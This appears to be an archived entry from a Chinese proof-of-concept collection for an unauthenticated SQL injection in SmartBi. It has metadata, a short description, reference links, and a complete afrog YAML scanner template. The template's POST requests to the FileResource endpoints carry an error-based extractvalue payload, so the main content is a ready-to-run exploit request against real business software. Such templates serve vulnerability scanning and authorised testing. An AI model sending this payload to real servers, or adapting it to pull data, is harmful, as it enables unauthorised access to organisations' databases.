---
title: 'smartbi-unauthenticated-sqli: SmartBi 全版本 SQl 注入'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: SmartBi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-unauthenticated-sqli.yaml
biupoc_url: https://poc.biu.life/ti/aAgeVstkESF936yQETn45XdDfnqLcMeQF20DtynxVhxtk2X9AhGvF1fC0fFtNUdZ_f6AI0JFTxhoaOevT8mTKmIgVDonidY0h-MZX6S4fzlN
references:
- https://github.com/emadshanab/goby-poc/blob/main/Smartbi%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5.json
- http://www.ol4three.com/2021/01/18/WEB/Exploit/Smartbi-%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93/
- https://ho1l0w-by.github.io/2023/09/21/Smartbi%E7%B3%BB%E5%88%97%E6%BC%8F%E6%B4%9E%E8%AF%A6%E8%A7%A3%EF%BC%9A/
- https://viz.greynoise.io/tags/smartbi-fileresource-sql-injection-exploit-attempt
---

# smartbi-unauthenticated-sqli: SmartBi 全版本 SQl 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aAgeVstkESF936yQETn45XdDfnqLcMeQF20DtynxVhxtk2X9AhGvF1fC0fFtNUdZ_f6AI0JFTxhoaOevT8mTKmIgVDonidY0h-MZX6S4fzlN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SmartBi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SmartBi 全版本存在未授权 SQL 注入漏洞，攻击者可通过构造恶意请求利用该漏洞获取数据库敏感信息。

## PoC

```yaml
id: smartbi-unauthenticated-sqli

info:
  name: SmartBi 全版本 SQl 注入
  author: xpoc
  severity: high
  verified: false
  description: |
    SmartBi 全版本存在未授权 SQL 注入漏洞，攻击者可通过构造恶意请求利用该漏洞获取数据库敏感信息。
  reference:
    - https://mp.weixin.qq.com/s/yeMhVYJks_wf6Po-sA6iOg
  tags: smartbi,sqli
  created: 2023/07/13

set:
  num: randomLowercase(5)
  md5num: md5(num)
  subst: substr(md5num, 6, 28)
rules:
  r0:
    request:
      method: POST
      path: /vision/FileResource
      body: op=OPEN&resId=LOGIN_BG_IMG%27%20AND%20extractvalue(1,concat(0,md5('{{num}}')))--+
    expression: response.status == 200 && response.body.bcontains(bytes(subst))
  r1:
    request:
      method: POST
      path: /smartbi/vision/FileResource
      body: op=OPEN&resId=LOGIN_BG_IMG%27%20AND%20extractvalue(1,concat(0,md5('{{num}}')))--+
    expression: response.status == 200 && response.body.bcontains(bytes(subst))
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_smartbi-unauthenticated-sqli-smartbi-全版本-sql-注入.yaml`](../../pocs/2025/2025_smartbi-unauthenticated-sqli-smartbi-全版本-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-unauthenticated-sqli.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Smartbi%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5.json
- http://www.ol4three.com/2021/01/18/WEB/Exploit/Smartbi-%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93/
- https://ho1l0w-by.github.io/2023/09/21/Smartbi%E7%B3%BB%E5%88%97%E6%BC%8F%E6%B4%9E%E8%AF%A6%E8%A7%A3%EF%BC%9A/
- https://viz.greynoise.io/tags/smartbi-fileresource-sql-injection-exploit-attempt
